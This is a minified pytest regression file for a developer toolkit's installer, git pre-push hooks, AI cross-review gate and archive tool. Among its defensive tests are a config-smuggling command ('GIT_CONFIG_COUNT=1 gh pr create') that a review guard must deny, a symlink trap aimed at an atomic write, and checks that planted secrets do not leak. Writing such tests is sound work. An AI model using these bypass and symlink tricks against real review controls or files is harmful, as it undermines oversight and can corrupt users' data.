 assert cr_mod._is_consistent_ok('Verdict: OK\n### Blocker\nNone\n### Major\nNone\n');p_inc=tp/'p-inc';_g(real_git,tp,env_g,'init','-q','-b','main',str(p_inc));(p_inc/'.git/broken.cfg').write_text('[bad\n');(p_inc/'.git/config').write_text((p_inc/'.git/config').read_text()+'\n[include]\n\tpath = broken.cfg\n');assert _wbv35.inspect_repo_local_hooks_fast(p_inc)['indeterminate']is True;h_bad=tp/'h-bad35';env_bad=_ec(h_bad);(h_bad/'code/corrupt').mkdir(parents=True);(h_bad/'code/corrupt/.git').write_text('gitdir: /nonexistent/gitdir\n');assert _run_t([str(REPO/'install.sh')],env_bad).returncode!=0;assert not(h_bad/'.gitconfig').exists()or 'hooksPath' not in(h_bad/'.gitconfig').read_text();s35=tp/'s35';s35.mkdir();(s35/'new.txt').write_text('NEW\n');d35=tp/'vault35/Plans/d35';d35.mkdir(parents=True);(d35/'01_first.txt').write_text('FIRST\n');(d35/'02_second.txt').write_text('SECOND\n');orig_ul=os.unlink;ul_calls=[0]
 def _mut_after_first_unlink(p_arg,*a,**kw):
  res=orig_ul(p_arg,*a,**kw)
  if str(p_arg)=='01_first.txt' and ul_calls[0]==0 and('dir_fd' in kw):ul_calls[0]+=1;mfd_u=os.open('02_second.txt',os.O_WRONLY|os.O_TRUNC,dir_fd=kw['dir_fd']);os.write(mfd_u,b'MUTATED_MID_CLEANUP\n');os.close(mfd_u)
  return res
 err_buf=_io.StringIO();old_va,old_h,old_st,old_err=(os.environ.get('VAULT_DIR'),os.environ.get('HOME'),os.environ.get('FACTORIO_WB_STATE'),_sys.stderr);os.environ['VAULT_DIR'],os.environ['HOME'],os.environ['FACTORIO_WB_STATE'],_sys.stderr=(str(tp/'vault35'),str(tp),str(tp/'st35'),err_buf);os.unlink=_mut_after_first_unlink
 try:assert arch_mod.main([str(s35),str(d35),'--overwrite'])==0
 finally:
  os.unlink=orig_ul;_sys.stderr=old_err
  for k_e,v_e in(('VAULT_DIR',old_va),('HOME',old_h),('FACTORIO_WB_STATE',old_st)):
   if v_e is None:os.environ.pop(k_e,None)
   else:os.environ[k_e]=v_e
 w_txt=err_buf.getvalue();assert 'partial' in w_txt.lower()and 'untouched' not in w_txt.lower();assert any((p.read_text()=='MUTATED_MID_CLEANUP\n' for p in list((tp/'st35').rglob('02_second.txt'))+list((tp/'vault35').rglob('02_second.txt'))));h_ch=tp/'h-ch35';env_ch=_ec(h_ch);bare_c=tp/'bc35.git';_init_bare(bare_c,env_ch);p_c=h_ch/'code/p-ch';p_c.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tp,env_ch,'init','-q','-b','main',str(p_c));_setup_repo_cfg(p_c,bare_c,env_ch);(p_c/'scripts').mkdir();_stub(p_c/'scripts/helper.sh','#!/bin/sh\necho HELPER_OK\n');_stub(p_c/'.git/hooks/pre-push','#!/bin/sh\n[ "$(basename "$0")" = "pre-push" ] || exit 11\n"$(dirname "$0")/../../scripts/helper.sh" || exit 12\necho ok > "$(dirname "$0")/ran-sibling.stamp"\nexit 0\n');(p_c/'f.txt').write_text('1\n');_gac(p_c,env_ch,'init','.');_inst_ok(env_ch);assert _rc0([_lbin(h_ch,'wb-git-pre-push'),'install','--repo',str(p_c)],env_ch);assert _run_t([real_git,'-C',str(p_c),'push','origin','main'],dict(env_ch,REVIEW_SKIP='t')).returncode==0;assert(p_c/'.git/hooks/ran-sibling.stamp').is_file();(p_c/'SHA256SUMS').write_text('0'*64+'  f.txt\n');_gac(p_c,env_ch,'add m','SHA256SUMS');m_oid=subprocess.check_output([real_git,'-C',str(p_c),'rev-parse','HEAD:SHA256SUMS'],env=env_ch).decode().strip();assert _wbv35._read_blobs_batched(str(p_c),[m_oid],max_blob_bytes=4)is None;deny_in=rg_mod.handle({'tool':'shell','command':'GIT_CONFIG_COUNT=1 gh pr create --title t'});assert deny_in is not None and 'REVIEW_SKIP' not in deny_in['reason']

def test_r36_reg(tmp_path:Path):
 tp=tmp_path;import sys as _sys,time as _t36
 for sp36 in(str(REPO),str(REPO/'lib')):
  if sp36 not in _sys.path:_sys.path.insert(0,sp36)
 import install as _inst36,wbclean as _wbc36,wbverify as _wbv36;arch_mod=_load_script('arch_r36',REPO/'bin'/'wb-archive-lab');real_git=REAL_GIT;h1=tp/'h1-36';env1=dict(_ec(h1),WB_INSTALL_TX_ID='tx36');p1=h1/'code/p1';p1.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tp,env1,'init','-q','-b','main',str(p1));_stub(p1/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');assert _run_t([str(REPO/'install.sh')],env1).returncode==0;(p1/'.git/config.lock').write_text('lk\n');assert _run_t([str(REPO/'install.sh'),'check'],dict(env1,WB_SIMULATE_CHECK_FAIL='1')).returncode!=0;pend_p=h1/'.cache/factorio-workbench/install-tx/pending.json';pdoc=json.loads(pend_p.read_text());pdoc['ts'] =_t36.time() -301.0;pend_p.write_text(json.dumps(pdoc));_wbc36.clean_dev_caches(home_dir=h1,tmp_dir=tp/'et36',dry_run=False);assert pend_p.is_file();assert _run_t([str(REPO/'install.sh')],env1).returncode!=0 and pend_p.is_file();(p1/'.git/config.lock').unlink();assert _run_t([str(REPO/'install.sh'),'check'],_ec(h1)).returncode!=0;assert not pend_p.exists()and(not(h1/'.local/bin/wb-git-pre-push').exists())and(not(p1/'.git/hooks/pre-push').exists());h2=tp/'h2-36';env2=_ec(h2);p2=h2/'code/p2';p2.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tp,env2,'init','-q','-b','main',str(p2));_stub(p2/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');orig_rec=_wbv36.record_repo_hook_install;old_env2=os.environ.copy()

 def _fail_rec_and_lock(*a, **kw):
  (p2/'.git/config.lock').write_text('lk2\n');raise RuntimeError('simulated registry failure')
 os.environ.update(env2);_wbv36.record_repo_hook_install=_fail_rec_and_lock
 try:assert _inst36.main(['install']) !=0
 finally:_wbv36.record_repo_hook_install=orig_rec;os.environ.clear();os.environ.update(old_env2)
 assert(h2/'.local/bin/wb-git-pre-push').is_file()and(h2/'.cache/factorio-workbench/install-tx/pending.json').is_file();(p2/'.git/config.lock').unlink();assert _run_t([str(REPO/'install.sh'),'check'],env2).returncode!=0;assert not(h2/'.local/bin/wb-git-pre-push').exists()and(not(p2/'.git/hooks/pre-push').exists());assert _run_t([real_git,'-C',str(p2),'config','--local','--get','core.hooksPath'],env2).returncode!=0;p_many=tp/'p-many';_g(real_git,tp,env1,'init','-q','-b','main',str(p_many));many_dir=tp/'many-src';many_dir.mkdir();many_paths= []
 for i in range(2500):mp_i=many_dir/f'm_{i}.txt';mp_i.write_text(f'manifest-{i}\n');many_paths.append(str(mp_i))
 oids_m=subprocess.check_output([real_git,'-C',str(p_many),'hash-object','-w','--stdin-paths'],input=('\n'.join(many_paths) +'\n').encode(),env=env1).decode().splitlines();got_m=_wbv36._read_blobs_batched(str(p_many),oids_m,timeout=10.0);assert got_m is not None and len(got_m) ==2500;s_mnt=tp/'s-mnt36';(s_mnt/'nested').mkdir(parents=True);(s_mnt/'nested/leak.txt').write_text('MOUNTED_SECRET\n');d_mnt=tp/'v36/Plans/out';orig_stx36=arch_mod._linux_statx_mnt_info;old_e36=os.environ.copy();os.environ.update({'VAULT_DIR':str(tp/'v36'),'HOME':str(tp),'FACTORIO_WB_STATE':str(tp/'st36')});arch_mod._linux_statx_mnt_info=lambda dfd,nm='': (200 if nm=='nested' else 100,nm=='nested')
 try:assert arch_mod.main([str(s_mnt),str(d_mnt)]) ==2 and(not d_mnt.exists())
 finally:arch_mod._linux_statx_mnt_info=orig_stx36;os.environ.clear();os.environ.update(old_e36)
 h_lg=tp/'h-lg36';env_lg=_ec(h_lg);_inst_ok(env_lg);bare_lg=tp/'blg.git';_init_bare(bare_lg,env_lg);p_lg=h_lg/'code/p-lg';p_lg.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tp,env_lg,'init','-q','-b','main',str(p_lg));_setup_repo_cfg(p_lg,bare_lg,env_lg)
 for idx_f in range(550):(p_lg/f'pad_{idx_f:04d}.txt').write_text('x\n')
 (p_lg/'scripts').mkdir();_stub(p_lg/'scripts/helper.sh','#!/bin/sh\nexit 0\n');(p_lg/'.git/hooks/state.txt').write_text('v1\n');_stub(p_lg/'.git/hooks/pre-push','#!/bin/sh\n"$(dirname "$0")/../../scripts/helper.sh" || exit 21\nd=$(dirname "$0")\necho v2 > "$d/.st.tmp" && mv "$d/.st.tmp" "$d/state.txt"\nexit 0\n');_gac(p_lg,env_lg,'init550','.');assert _rc0([_lbin(h_lg,'wb-git-pre-push'),'install','--repo',str(p_lg)],env_lg);assert _run_t([real_git,'-C',str(p_lg),'push','origin','main'],dict(env_lg,REVIEW_SKIP='lg')).returncode==0;assert(p_lg/'.git/hooks/state.txt').read_text() =='v2\n';_run_ok([_lbin(h_lg,'wb-memory'),'add','Private Lg Rule','--tags','vulkan,shader','--body','PRIVATE_LG_ONLY_SECRET','--cwd',str(p_lg)],env_lg);hook_mi=str(h_lg/'.local/share/factorio-workbench/hooks/memory-inject.py');r_nocwd=_run_t([hook_mi],dict(env_lg,WB_HOOK_ADAPTER='codex',WB_ALLOW_UNTAGGED_MEMORIES='1'),input=json.dumps({'hook_event_name':'UserPromptSubmit','session_id':'nc1','prompt':'check vulkan shader'}),cwd=str(p_lg));assert 'PRIVATE_LG_ONLY_SECRET' not in r_nocwd.stdout;_g(real_git,p_lg,env_lg,'checkout','-q','-b','side36');(p_lg/'side36.txt').write_text('s\n');_gac(p_lg,env_lg,'side commit','side36.txt');patch36=subprocess.check_output([real_git,'-C',str(p_lg),'format-patch','-1','--stdout','HEAD'],env=env_lg);_g(real_git,p_lg,env_lg,'checkout','-q','main');(p_lg/'main36.txt').write_text('m\n');_gac(p_lg,env_lg,'main commit','main36.txt');_stub(p_lg/'.git/hooks/commit-msg','#!/bin/sh\necho CM_REJECT >&2\nexit 1\n');_stub(p_lg/'.git/hooks/applypatch-msg','#!/bin/sh\ncm="$(git rev-parse --git-path hooks/commit-msg)"\n[ -x "$cm" ] && exec "$cm" "$@"\nexit 0\n');r_mrg=_run_t([real_git,'-C',str(p_lg),'merge','--no-ff','-m','m','side36'],env_lg);assert r_mrg.returncode!=0 and 'CM_REJECT' in r_mrg.stderr;_run_t([real_git,'-C',str(p_lg),'merge','--abort'],env_lg);r_am=subprocess.run([real_git,'-C',str(p_lg),'am'],input=patch36,env=env_lg,capture_output=True,text=False);assert r_am.returncode!=0 and b'CM_REJECT' in r_am.stderr

def test_r37_reg(tmp_path:Path):
 b=tmp_path;import hashlib as _hl37,sys as _sys,time as _t37
 for y in(str(REPO),str(REPO/'lib')):
  if y not in _sys.path:_sys.path.insert(0,y)
 import install as _inst37,wbmemory as _wbm37,wbverify as _wbv37;_q=_load_script('cr_r37',REPO/'bin'/'cross-review');_f=_load_script('wbmb_r37',REPO/'bin'/'wb-memory');d=REAL_GIT;c=b/'h1-37';a=_ec(c);_inst_ok(a);z=b/'b1-37.git';_init_bare(z,a);p1=c/'code/p1';p1.parent.mkdir(parents=True,exist_ok=True);_g(d,b,a,'init','-q','-b','main',str(p1));_setup_repo_cfg(p1,z,a);(p1/'a.txt').write_text('1\n');_gac(p1,a,'init','.');(p1/'.git/hooks/sib_dir').mkdir(parents=True,exist_ok=True);(p1/'.git/hooks/sib_dir/keep.txt').write_text('DO_NOT_DELETE\n');(p1/'.git/hooks/conc.txt').write_text('USER_V1\n');_stub(p1/'.git/hooks/pre-push',f"""#!/bin/sh\n[ "$(basename "$0")" = "pre-push" ] || exit 11\nd=$(dirname "$0")\nrm -f "$d/sib_dir"\necho USER_CONC_EDIT > {str(p1/'.git/hooks/conc.txt')!r}\necho HOOK_STAGED > "$d/.c.tmp"\nexit 1\n""")
 assert _rc0([_lbin(c,'wb-git-pre-push'),'install','--repo',str(p1),'--preserve-local-hooks'],a);assert _run_t([d,'-C',str(p1),'push','origin','main'],dict(a,REVIEW_SKIP='t')).returncode!=0;assert(p1/'.git/hooks/sib_dir/keep.txt').is_file()and(p1/'.git/hooks/conc.txt').read_text() =='USER_CONC_EDIT\n';f=b/'h2-37';n=dict(_ec(f),WB_INSTALL_TX_ID='tx37');g=f/'code/p2';g.parent.mkdir(parents=True,exist_ok=True);_g(d,b,n,'init','-q','-b','main',str(g));_stub(g/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');assert _run_t([str(REPO/'install.sh')],n).returncode==0;(g/'.git/config.lock').write_text('lk\n');assert _run_t([str(REPO/'install.sh'),'check'],dict(n,WB_SIMULATE_CHECK_FAIL='1')).returncode!=0;o=f/'.cache/factorio-workbench/install-tx/pending.json';assert o.is_file();assert _run_t([str(REPO/'install.sh'),'uninstall'],_ec(f)).returncode!=0 and o.is_file()and(f/'.local/bin/wb-git-pre-push').is_file();(g/'.git/config.lock').unlink();assert _run_t([str(REPO/'install.sh'),'check'],_ec(f)).returncode!=0 and(not o.exists());h=b/'h-crash37';_n=_ec(h);(h/'.gemini').mkdir(parents=True);(h/'.gemini/GEMINI.md').write_text('# Pre-crash user notes\n');_s=_run_c(['python3','-c',f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install;(os.environ.update({{'WB_SKIP_VAULT_SEED':'1'}}));install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False),_before_replace_hook=lambda _d:(os._exit(99) if str(_d).endswith('AGENTS.md') else None))"],_n);assert _s.returncode==99 and(h/'.cache/factorio-workbench/install-tx/pending.json').is_file();assert _run_t([str(REPO/'install.sh'),'check'],_n).returncode!=0;assert(h/'.gemini/GEMINI.md').read_text() =='# Pre-crash user notes\n';i=b/'shared-ext-hd';i.mkdir();_stub(i/'pre-push','#!/bin/sh\nexit 0\n');j=b/'ps1';k=b/'ps2'
 for p in(j,k):_g(d,b,a,'init','-q','-b','main',str(p));_g(d,p,a,'config','--local','core.hooksPath',str(i));assert _rc0([_lbin(c,'wb-git-pre-push'),'install','--repo',str(p)],a)
 assert _rc0([_lbin(c,'wb-git-pre-push'),'uninstall','--repo',str(j)],a);assert _wbv37._is_active_managed_pre_push(i/'pre-push');assert _rc0([_lbin(c,'wb-git-pre-push'),'uninstall','--repo',str(k)],a);assert not _wbv37._is_our_managed_hook(i/'pre-push');assert _q._is_substantive_valid_outcome('Verdict: ISSUES\n### Blocker\n')is False;assert _rc0([_lbin(c,'wb-git-pre-push'),'uninstall','--repo',str(p1)],a);(p1/'.git/hooks/pre-push').unlink();_push_seed(p1,a,'main');l=_lbin(c,'cross-review');(p1/'a.txt').write_text('2\n');_gac(p1,a,'c2','a.txt');_stub(c/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Blocker\\n'\n");assert _rc0([l,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p1),'--diff','origin/main...HEAD','--round','1'],a);m=b/'n37.md';m.write_text('Fixed.\n');_stub(c/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Minor:** nit at a.txt:1\\n'\n");assert _rc0([l,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p1),'--diff','origin/main...HEAD','--round','2','--notes',str(m)],a);assert _run_t([d,'-C',str(p1),'push','origin','main'],a).returncode!=0;_stub(c/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Major:** real at a.txt:1\\n'\n");assert _rc0([l,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p1),'--diff','origin/main...HEAD','--round','1'],a);_stub(c/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Minor:** nit at a.txt:1\\n'\n");assert _rc0([l,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p1),'--diff','origin/main...HEAD','--round','2','--notes',str(m)],a);(p1/'a.txt').write_text('3\n');_gac(p1,a,'c3','a.txt');assert _rc0([l,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p1),'--diff','origin/main...HEAD','--round','2','--notes',str(m)],a);assert _run_t([d,'-C',str(p1),'push','origin','main'],a).returncode!=0;q=b/'t37';q.mkdir();e=q/'exec-lab';e.mkdir();_stub(e/'run.sh','#!/bin/sh\necho ok\n');s=b/'v-override37';t=dict(a,VAULT_DIR=str(s),WB_TMP_DIR=str(q),WB_DEEP_LAB_MIN_BYTES='1');assert _rc0([_lbin(c,'wb-archive-lab'),str(e),str(s/'Plans/2026-12-27-exec-lab')],t);_k=s/'Plans/2026-12-27-exec-lab/run.sh';assert os.access(_k,os.X_OK);_x=_run_t([_lbin(c,'wb-status'),'--deep'],t);assert 'exec-lab' not in _x.stdout;os.chmod(_k,420);_p=_run_t([_lbin(c,'wb-status'),'--deep'],t);assert 'exec-lab' in _p.stdout;_y=_hl37.sha256((p1/'a.txt').read_bytes()).hexdigest();(p1/'dup_glb_manifest.json').write_text('{"assets":[{"path":"missing.bin","sha256":"'+'0'*64+'"}],"assets":[{"path":"a.txt","sha256":"'+_y+'"}]}');_gac(p1,a,'dup','dup_glb_manifest.json');assert _wbv37.verify_committed_tree_manifests(str(p1),rev='HEAD',verify_hashes=True)['ok']is False;pid_f=b/'slow-probe.pid';_i=b/'slow-fac';_stub(_i,f'#!/bin/sh\nsleep 30 &\ncpid=$!\necho "$$ $cpid" > {str(pid_f)!r}\nexit 0\n');_run_t([_lbin(c,'wb-status')],dict(a,FACTORIO_BIN=str(_i),WB_STATUS_BUDGET_MS='200'));assert pid_f.is_file()
 for spid in(int(x)for x in pid_f.read_text().split()if x.isdigit()):
  _t37.sleep(0.05);u=True
  try:
   os.kill(spid,0)
   if ') Z ' in Path(f'/proc/{spid}/stat').read_text():u=False
  except(ProcessLookupError,FileNotFoundError):u=False
  assert not u
 v=b/'victim.txt';v.write_text('SAFE\n');w=b/'md37';w.mkdir(mode=448);(w/f'.note.md.{os.getpid()}.tmp').symlink_to(v);_f._atomic_write_md(w/'note.md','---\nname: n\n---\nhi\n');assert v.read_text() =='SAFE\n'

def test_r38_reg(tmp_path):
 c=tmp_path;import hashlib as _hl38,sys as _sys,time as _t38
 for t in(str(REPO),str(REPO/'lib')):
  if t not in _sys.path:_sys.path.insert(0,t)
 import wbconf as _wbc38,wbverify as _wbv38;f=REAL_GIT;d=c/'h1-38';i=_ec(d);(d/'.gemini').mkdir(parents=True);(d/'.gemini/GEMINI.md').write_text('# Pre-crash GEMINI\n');(d/'.gitconfig').write_text('[user]\n\tname = U\n\temail = u@e.com\n');h=d/'code/p-pres';h.parent.mkdir(parents=True,exist_ok=True);_g(f,c,i,'init','-q','-b','main',str(h));_stub(h/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');w=f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install,wbverify;orig=wbverify.install_global_git_hooks;wbverify.install_global_git_hooks=lambda *a,**kw:os._exit(98);install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False))";n=_run_c(['python3','-c',w],i);assert n.returncode==98;assert _run_t([f,'-C',str(h),'config','--local','--get','core.hooksPath'],i).returncode==0;(d/'.gitconfig').write_text('[user]\n\tname = U\n\temail = u@e.com\n[alias]\n\tst = status\n');(d/'vault').mkdir(parents=True,exist_ok=True);(d/'vault/Open Threads.md').write_text('# User created post-crash thread!\n');assert _run_t([str(REPO/'install.sh'),'check'],i).returncode!=0;assert(d/'.gemini/GEMINI.md').read_text()=='# Pre-crash GEMINI\n';assert 'st = status' in(d/'.gitconfig').read_text();assert(d/'vault/Open Threads.md').read_text()=='# User created post-crash thread!\n';assert _run_t([f,'-C',str(h),'config','--local','--get','core.hooksPath'],i).returncode!=0;assert not(h/'.git/hooks/pre-push').exists()and(not(d/'.local/bin/wb-git-pre-push').exists());e=c/'h2-38';b=_ec(e);_inst_ok(b);m=e/'.cache/factorio-workbench/install-tx';m.mkdir(parents=True,exist_ok=True);(m/'pending.json').write_text(json.dumps({'ts':_t38.time(),'home':str(e.resolve()),'repo_real':str((c/'other-checkout').resolve()),'tx_id':'foreign-rb','rollback_incomplete':True,'snapshot':{},'post_snapshot':None,'journal':{}}));assert _run_t([str(REPO/'install.sh'),'uninstall'],b).returncode!=0 and(m/'pending.json').is_file();(m/'pending.json').unlink();u=c/'bwt38.git';_init_bare(u,b);a=e/'code/pm38';a.parent.mkdir(parents=True,exist_ok=True);_g(f,c,b,'init','-q','-b','main',str(a));_setup_repo_cfg(a,u,b);(a/'a.txt').write_text('1\n');_gac(a,b,'init','.');_push_seed(a,b,'main');_g(f,a,b,'config','extensions.worktreeConfig','true');j=c/'wt1-38';k=c/'wt2-38';l=c/'sh-wt-hd38';l.mkdir();_stub(l/'pre-push','#!/bin/sh\nexit 0\n')
 for g,y in((j,'br1'),(k,'br2')):_g(f,a,b,'worktree','add','-q','-b',y,str(g),'main');_g(f,g,b,'config','--worktree','core.hooksPath',str(l));assert _rc0([_lbin(e,'wb-git-pre-push'),'install','--repo',str(g)],b)
 assert _rc0([_lbin(e,'wb-git-pre-push'),'uninstall','--repo',str(j)],b);assert _wbv38._is_active_managed_pre_push(l/'pre-push');assert _rc0([_lbin(e,'wb-git-pre-push'),'uninstall','--repo',str(k)],b);assert not _wbv38._is_our_managed_hook(l/'pre-push');o=_lbin(e,'cross-review');(a/'a.txt').write_text('2\n');_gac(a,b,'c2','a.txt');_stub(e/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Major:** fix a.txt:1\\n'\n");assert _rc0([o,'--reviewer','codex','--kind','code','--goal','g','--repo',str(a),'--diff','origin/main...HEAD','--round','1'],b);p=c/'n38.md';p.write_text('Fixed.\n');_stub(e/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nsleep 0.2\nprintf 'Verdict: ISSUES\\n- **Minor:** nit\\n'\n");z=subprocess.Popen([o,'--reviewer','codex','--kind','code','--goal','g','--repo',str(a),'--diff','origin/main...HEAD','--round','2','--notes',str(p)],env=dict(b,CLAUDE_SESSION_ID='sa'),stdout=subprocess.PIPE,stderr=subprocess.PIPE);_t=subprocess.Popen([o,'--reviewer','codex','--kind','code','--goal','g','--repo',str(a),'--diff','origin/main...HEAD','--round','2','--notes',str(p)],env=dict(b,CLAUDE_SESSION_ID='sb'),stdout=subprocess.PIPE,stderr=subprocess.PIPE);assert z.wait(timeout=15)==0 and _t.wait(timeout=15)==0;st_cr=e/'.local/share/factorio-workbench/state/cross-review';_l=sum((1 for nm in('sa.json','sb.json')if json.loads((st_cr/nm).read_text()).get('authorizes_push')is True));assert _l==1;assert _rc0([f,'-C',str(a),'push','origin','main'],b);(a/'run.sh').write_text('#!/bin/sh\necho hi\n');os.chmod(a/'run.sh',420);_q=_hl38.sha256((a/'run.sh').read_bytes()).hexdigest();(a/'ARCHIVE_MANIFEST.json').write_text(json.dumps({'files':['run.sh'],'assets':[{'path':'run.sh','sha256':_q,'bytes':len((a/'run.sh').read_bytes()),'executable':True}]}));_gac(a,b,'bad exec mode','run.sh','ARCHIVE_MANIFEST.json');assert _wbv38.verify_committed_tree_manifests(str(a),rev='HEAD',verify_hashes=True)['ok']is False;os.chmod(a/'run.sh',493);_gac(a,b,'fix exec mode','run.sh');assert _wbv38.verify_committed_tree_manifests(str(a),rev='HEAD',verify_hashes=True,check_disk_hashes=True)['ok']is True;os.chmod(a/'run.sh',420);assert _wbv38.verify_committed_tree_manifests(str(a),rev='HEAD',verify_hashes=True,check_disk_hashes=True)['ok']is False;pid_f38=c/'orphan38.pids';v=c/'slow38';_stub(v, f'#!/bin/sh\nsleep 30 &\ncpid=$!\necho "$$ $cpid" > {str(pid_f38)!r}\nexit 0\n');_run_t([_lbin(e,'wb-status')],dict(b,FACTORIO_BIN=str(v),WB_STATUS_BUDGET_MS='35'));assert pid_f38.is_file()
 for opid in(int(x)for x in pid_f38.read_text().split()if x.isdigit()):
  _t38.sleep(0.05);q=True
  try:
   os.kill(opid,0)
   if ') Z ' in Path(f'/proc/{opid}/stat').read_text():q=False
  except(ProcessLookupError,FileNotFoundError):q=False
  assert not q
 s=c/'j38';s.mkdir();_wbc38.atomic_write_json(s/'a.json',{'ok':True});assert not list(s.glob('*.tmp'))

def test_r39_reg(tmp_path:Path):
 tp=tmp_path;import hashlib as _hl39,shutil as _sh39,sys as _sys,time as _t39
 for sp39 in(str(REPO),str(REPO/'lib')):
  if sp39 not in _sys.path:_sys.path.insert(0,sp39)
 import wbclean as _wbcl39,wbconf as _wbc39,wbverify as _wbv39;arch_mod=_load_script('arch_r39',REPO/'bin'/'wb-archive-lab');cr_mod=_load_script('cr_r39',REPO/'bin'/'cross-review');real_git=REAL_GIT
 for bnd_idx,kill_mode in((1,'after_old_move'), (2,'after_old_gone')):
  hd1=tp/f'h-disp-{bnd_idx}';ed1=_ec(hd1);dir_sk=hd1/'.agents/skills/cross-review';dir_sk.mkdir(parents=True);sk_b=f'KEEP_{bnd_idx}\n'.encode();(dir_sk/'SKILL.md').write_bytes(sk_b);st_f=hd1/'.local/share/factorio-workbench/install-state.json';st_f.parent.mkdir(parents=True,exist_ok=True);st_f.write_text(json.dumps({'skills':[str(dir_sk)],'skill_files':{str(dir_sk):{'SKILL.md':_hl39.sha256(sk_b).hexdigest()}}}));code_d1=f"import os,shutil,sys;sys.path.insert(0,{str(REPO)!r});import install;orig_rep=os.replace\ndef _hr(s,d,*a,**kw):\n orig_rep(s,d,*a,**kw)\n if str(d).endswith('.old') and 'cross-review' in str(d):\n  if {kill_mode!r}=='after_old_gone': shutil.rmtree(d)\n  os._exit(91)\nos.replace=_hr;install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False))";rk1=_run_c(['python3','-c',code_d1],ed1);assert rk1.returncode==91;assert _run_t([str(REPO/'install.sh'),'check'],ed1).returncode!=0;assert dir_sk.is_dir()and(dir_sk/'SKILL.md').read_text() ==f'KEEP_{bnd_idx}\n';assert not list((hd1/'.agents/skills').glob('*.old'))
 hd_unmg=tp/'h-disp-unmg';ed_un=_ec(hd_unmg);dir_bin=hd_unmg/'.local/bin/wb-run';dir_bin.mkdir(parents=True);(dir_bin/'keep.txt').write_text('KEEP_BIN\n');assert _run_t([str(REPO/'install.sh')],ed_un).returncode!=0 and(dir_bin/'keep.txt').read_text()=='KEEP_BIN\n'
 hg2=tp/'h-gh2';hg2.mkdir(parents=True,exist_ok=True);eg2=_ec(hg2);ext_gh=tp/'ext-gh2';ext_gh.mkdir();_stub(ext_gh/'pre-push','#!/bin/sh\necho USER_GLOBAL_EXT_OK\n');(hg2/'.gitconfig').write_text(f'[user]\n\tname = U\n\temail = u@e.com\n[core]\n\thooksPath = {ext_gh}\n');code_g2=f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install;orig_rep=os.replace\ndef _hr2(s,d,*a,**kw):\n orig_rep(s,d,*a,**kw)\n if str(d)=={str(ext_gh/'pre-push')!r}: os._exit(92)\nos.replace=_hr2;install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False))";rk2=_run_c(['python3','-c',code_g2],eg2);assert rk2.returncode==92;assert _wbv39._is_our_managed_pre_push_wrapper(ext_gh/'pre-push');assert _run_t([str(REPO/'install.sh'),'check'],eg2).returncode!=0;assert 'USER_GLOBAL_EXT_OK' in(ext_gh/'pre-push').read_text()and(not(ext_gh/'pre-push.wb-chained').exists())and(not(hg2/'.local/bin/wb-git-pre-push').exists());ht3=tp/'h-wal3';et3=_ec(ht3);(ht3/'.gemini').mkdir(parents=True);(ht3/'.gemini/GEMINI.md').write_text('# Pre-WAL3\n');code_t3=f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install;install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False),_before_replace_hook=lambda p:(os._exit(93) if str(p).endswith('AGENTS.md') else None))";assert _run_c(['python3','-c',code_t3],et3).returncode==93;tx3=ht3/'.cache/factorio-workbench/install-tx';wal3=tx3/'journal.jsonl';pend3=tx3/'pending.json';orig_wal_b=wal3.read_bytes();orig_pend_b=pend3.read_bytes();wal3.write_bytes(b'{BAD_INTERIOR_JSON}\n'+orig_wal_b)
 for act3 in(['check'], [], ['uninstall']):assert _run_t([str(REPO/'install.sh'), *act3],et3).returncode!=0;assert pend3.is_file()and wal3.is_file()
 res_cl3=_wbcl39.clean_dev_caches(home_dir=ht3,tmp_dir=tp/'t3',now=_t39.time() +9999);assert pend3.is_file()and wal3.is_file();wal3.write_bytes(orig_wal_b+b'{"op":"post","path":"/torn');assert _run_t([str(REPO/'install.sh'),'check'],et3).returncode!=0;assert(ht3/'.gemini/GEMINI.md').read_text() =='# Pre-WAL3\n' and(not pend3.exists());pend3.write_text('{corrupt-pending-json');_wbcl39.clean_dev_caches(home_dir=ht3,tmp_dir=tp/'t3',now=_t39.time() +9999);assert pend3.is_file()and _run_t([str(REPO/'install.sh'),'check'],et3).returncode!=0 and pend3.is_file()
 if os.geteuid() !=0:
  pend3.write_bytes(orig_pend_b);os.chmod(pend3,0)
  try:
   _wbcl39.clean_dev_caches(home_dir=ht3,tmp_dir=tp/'t3',now=_t39.time() +9999);assert pend3.is_file()and _run_t([str(REPO/'install.sh'),'check'],et3).returncode!=0 and pend3.is_file()
  finally:os.chmod(pend3,384)
